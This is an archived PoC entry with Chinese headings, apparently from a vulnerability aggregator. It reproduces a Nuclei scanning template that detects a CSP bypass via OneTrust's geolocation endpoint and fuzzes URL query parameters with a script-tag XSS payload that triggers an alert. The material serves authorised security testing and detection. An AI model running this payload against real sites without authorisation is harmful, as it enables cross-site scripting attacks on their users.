---
title: 'onetrust-geolocation-csp-bypass: Content-Security-Policy Bypass - OneTrust Geolocation'
cve: ''
severity: 中危
type: ''
vendor: ''
product: OneTrust Geolocation
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/onetrust-geolocation-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/8yUmTU6DGM5gbAxJYNpolOBQELP5uNltR8qH8uO6ltyOrQ_XtbNzC_-4ub5VTGjKr8eCbL_XThv49HUdGFJOUswNodq6r0Ql-IuULqmwyFKHibjpvfLvf_UOpc9UsZsjNw
references:
- https://developer.onetrust.com/onetrust/docs/content-security-policy-cdn
- https://stackoverflow.com/questions/75119278/content-security-policy-csp-problem-with-dynamic-inline-style-during-onetrus
- https://developer.onetrust.com/onetrust/docs/custom-geolocation-integration
- https://my.onetrust.com/s/article/UUID-2229ff55-895a-11da-1b5f-79e1785b6e02
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://my.onetrust.com/s/article/UUID-607a529f-8d6b-8085-adac-8172bfde9159
- https://www.softcrylic.com/blogs/debugging-onetrust-lesser-known-tips-tricks/
---

# onetrust-geolocation-csp-bypass: Content-Security-Policy Bypass - OneTrust Geolocation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/8yUmTU6DGM5gbAxJYNpolOBQELP5uNltR8qH8uO6ltyOrQ_XtbNzC_-4ub5VTGjKr8eCbL_XThv49HUdGFJOUswNodq6r0Ql-IuULqmwyFKHibjpvfLvf_UOpc9UsZsjNw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：OneTrust Geolocation
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: onetrust-geolocation-csp-bypass

info:
  name: Content-Security-Policy Bypass - OneTrust Geolocation
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,onetrust-geolocation,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "onetrust.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: onetrust_geolocation_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://geolocation.onetrust.com/cookieconsentpub/v1/geo/location/alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "onetrust_geolocation_csp_xss == true"
# digest: 490a004630440220667c71bdbf93287084ab6172a2b712b219bc2a6db855a7d9f419af54c78ccdae02206b8e13b202d9d25eacb99bcada0017a9cff82738821559fcae2d2421476f0c16:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_onetrust-geolocation-csp-bypass-content-security-policy-bypass-onetrust-geolocation.yaml`](../../pocs/2025/2025_onetrust-geolocation-csp-bypass-content-security-policy-bypass-onetrust-geolocation.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/onetrust-geolocation-csp-bypass.yaml
- https://developer.onetrust.com/onetrust/docs/content-security-policy-cdn
- https://stackoverflow.com/questions/75119278/content-security-policy-csp-problem-with-dynamic-inline-style-during-onetrus
- https://developer.onetrust.com/onetrust/docs/custom-geolocation-integration
- https://my.onetrust.com/s/article/UUID-2229ff55-895a-11da-1b5f-79e1785b6e02
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://my.onetrust.com/s/article/UUID-607a529f-8d6b-8085-adac-8172bfde9159
- https://www.softcrylic.com/blogs/debugging-onetrust-lesser-known-tips-tricks/
